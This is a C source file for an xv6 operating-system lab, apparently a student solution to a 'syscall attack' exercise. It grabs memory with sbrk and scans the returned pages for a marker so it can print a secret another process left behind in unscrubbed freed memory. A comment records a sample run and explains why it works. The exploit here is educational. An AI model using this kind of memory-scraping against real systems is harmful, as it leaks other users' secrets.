#include "kernel/types.h"
#include "kernel/fcntl.h"
#include "user/user.h"
#include "kernel/riscv.h"

#define DATASIZE (8*4096)

/*
 * -------------------------------------------------------------------------
 *  RECORDED RUN AND WHAT IT SHOWS
 * -------------------------------------------------------------------------
 *
 *   $ secret 123abc          (with temporary address printfs added)
 *   data at 0x0000000000001010
 *   data+16 at 0x0000000000001020
 *   $ attack                 run 1: every pg 0x4000..0xb000 misses
 *   $ attack                 run 2: matches at the first page
 *   123abc
 *
 *   Question                          Short answer
 *   --------------------------------  -----------------------------------
 *   Why does sizeof(*argv[1]) add 1   *argv[1] is one char; sizeof reads
 *   byte, not the length of "123abc"? the type at compile time. Use
 *                                     strlen(argv[1]) (6) for the length.
 *   Why does run 1 miss?              The secret's frame sits 17 pages
 *                                     deep in the free list; sbrk pops
 *                                     only 8. Run 2 finds it at page 0.
 *   Why 0x4020 here, not 0x1020?      Both are virtual addresses in
 *                                     different page tables that map the
 *                                     same physical frame; the page
 *                                     offset 0x20 is what carries over.
 *   Why sbrk 8 pages, not ~32 bytes?  sbrk hands out whole frames in
 *                                     free-list order, so the request
 *                                     size picks how deep you reach, not
 *                                     which frame you get.
 *
 * Long form: "Questions from the recorded run" in
 * docs/labs/15-syscall-attack.md.
 */

int
main(int argc, char *argv[])
{
  (void)argc;
  (void)argv;
  // Your code here.
  char *p = sbrk(DATASIZE); // eager: kalloc'd pages are not scrubbed
  if (p == (char *)-1)
    exit(1);
  printf("p at %p\n", p);

  /*
   * secret.c's data[] starts at va 0x1010, so in its data page the marker
   * "This may help." sits at page offset 0x10 (16 bytes) and the secret at
   * 0x20. Scan every page sbrk handed back for that marker.
   */
  for (int off = 0; off < DATASIZE; off += PGSIZE) {
    char *pg = p + off;
    printf("pg at %p\n", pg);
    if (strcmp(pg + 0x10, "This may help.") == 0) {
      write(1, pg + 0x20, 8);
      write(1, "\n", 1);
      exit(0);
    }
  }

  exit(1);
}
